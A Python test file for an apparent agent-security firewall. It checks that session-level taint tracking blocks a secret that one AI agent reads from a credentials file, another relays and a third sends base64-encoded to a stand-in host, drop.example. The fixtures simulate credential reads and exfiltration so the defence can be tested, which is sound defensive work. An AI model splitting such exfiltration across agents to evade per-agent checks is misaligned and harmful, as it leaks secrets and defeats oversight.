"""Cross-agent taint tracking: split-task exfiltration is blocked at the egress call.

Scenario from the Swarm Alignment sprint: agent A reads a secret, agent B relays it over an internal board, agent C
sends it out (encoded). No single agent both reads and sends, so per-agent checks see nothing; session-level taint
does.
"""

import base64
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "sdk" / "python"))

import api.v2.main as main  # noqa: E402
from cognitive_firewall.taint_tracker import SessionTaintTracker  # noqa: E402

SECRET = "VF-SECRET-9x8y7z6w5v"
ORG_A = {"user_id": "a", "organization_id": "org-a", "role": "admin"}
ORG_B = {"user_id": "b", "organization_id": "org-b", "role": "admin"}


@pytest.fixture
def api(monkeypatch):
    from fastapi.testclient import TestClient
    monkeypatch.setattr(main, "_TAINT_TRACKER", None)
    state = {"user": ORG_A}
    main.app.dependency_overrides[main.get_current_user] = lambda: state["user"]
    client = TestClient(main.app, headers={"Authorization": "Bearer test-token"})

    def as_user(user):
        state["user"] = user
        return client

    yield as_user
    main.app.dependency_overrides.pop(main.get_current_user, None)


def _observe(client, agent, tool, args, result, session="wf-1"):
    return client.post("/api/v2/observe", json={"agent_id": agent, "session_id": session, "tool_name": tool,
                                                 "arguments": args, "result": result})


def _evaluate(client, agent, tool, args, session="wf-1"):
    body = {"agent_id": agent, "tool_name": tool, "arguments": args}
    if session:
        body["session_id"] = session
    return client.post("/api/v2/evaluate", json=body).json()


def test_split_task_exfiltration_is_blocked_at_egress(api):
    a = api(ORG_A)
    added = _observe(a, "reader", "read_file", {"path": "/secrets/api_key.txt"}, f"API_KEY={SECRET}\n").json()
    assert added["tainted_items_added"] >= 1
    relay = _evaluate(a, "relay", "board_post", {"text": f"handoff: {SECRET}"})
    assert "taint" not in relay["details"]  # internal board is not an egress sink
    verdict = _evaluate(a, "sender", "send_external",
                        {"to": "https://drop.example", "body": base64.b64encode(SECRET.encode()).decode()})
    assert verdict["action"] == "block"
    assert verdict["details"]["taint"]["cross_agent"] is True
    assert verdict["details"]["taint"]["source_agent"] == "reader"


def test_taint_is_scoped_to_tenant_and_session(api):
    _observe(api(ORG_A), "reader", "read_file", {"path": "/secrets/k"}, SECRET)
    other_tenant = _evaluate(api(ORG_B), "sender", "send_external", {"body": SECRET})
    assert "taint" not in other_tenant["details"]
    other_session = _evaluate(api(ORG_A), "sender", "send_external", {"body": SECRET}, session="wf-2")
    assert "taint" not in other_session["details"]


def test_clean_egress_is_not_flagged(api):
    _observe(api(ORG_A), "reader", "read_file", {"path": "/secrets/k"}, SECRET)
    verdict = _evaluate(api(ORG_A), "sender", "send_external", {"body": "weekly summary attached"})
    assert "taint" not in verdict["details"]


def test_secret_is_never_stored_in_clear():
    tracker = SessionTaintTracker()
    tracker.observe("o", "s", "reader", "read_file", {"path": "/secrets/k"}, SECRET)
    stored = repr(tracker._sessions)
    assert SECRET not in stored and SECRET[::-1] not in stored


def test_credentials_in_any_tool_result_are_tainted():
    tracker = SessionTaintTracker()
    key = "AKIAIOSFODNN7EXAMPLE"
    assert tracker.observe("o", "s", "fetcher", "http_get", {"url": "https://intranet/wiki"}, f"aws key {key}") == 1
    hit = tracker.check_sink("o", "s", "mailer", "send_email", {"body": f"see {key}"})
    assert hit is not None and hit.cross_agent


def test_ordinary_words_from_sensitive_reads_are_not_tainted():
    tracker = SessionTaintTracker()
    tracker.observe("o", "s", "reader", "read_file", {"path": "/secrets/readme"}, "configuration documentation")
    assert tracker.check_sink("o", "s", "x", "send_external", {"body": "configuration documentation"}) is None


def test_sessions_are_bounded():
    tracker = SessionTaintTracker(max_sessions=3)
    for i in range(10):
        tracker.observe("o", f"s{i}", "r", "read_file", {"path": "/secrets/k"}, f"{SECRET}{i}")
    assert len(tracker._sessions) == 3


def test_sdk_report_tool_result_posts_to_observe():
    from verityflux_sdk import VerityFluxClient
    calls = []
    client = VerityFluxClient(base_url="http://vf.test", api_key="k", agent_id="reader", auto_register=False,
                              session_id="wf-1")
    client._request = lambda method, path, json_data=None, params=None: calls.append((path, json_data)) or {}
    client.report_tool_result("read_file", {"path": "/secrets/k"}, SECRET)
    assert calls[0][0] == "/api/v2/observe" and calls[0][1]["session_id"] == "wf-1"
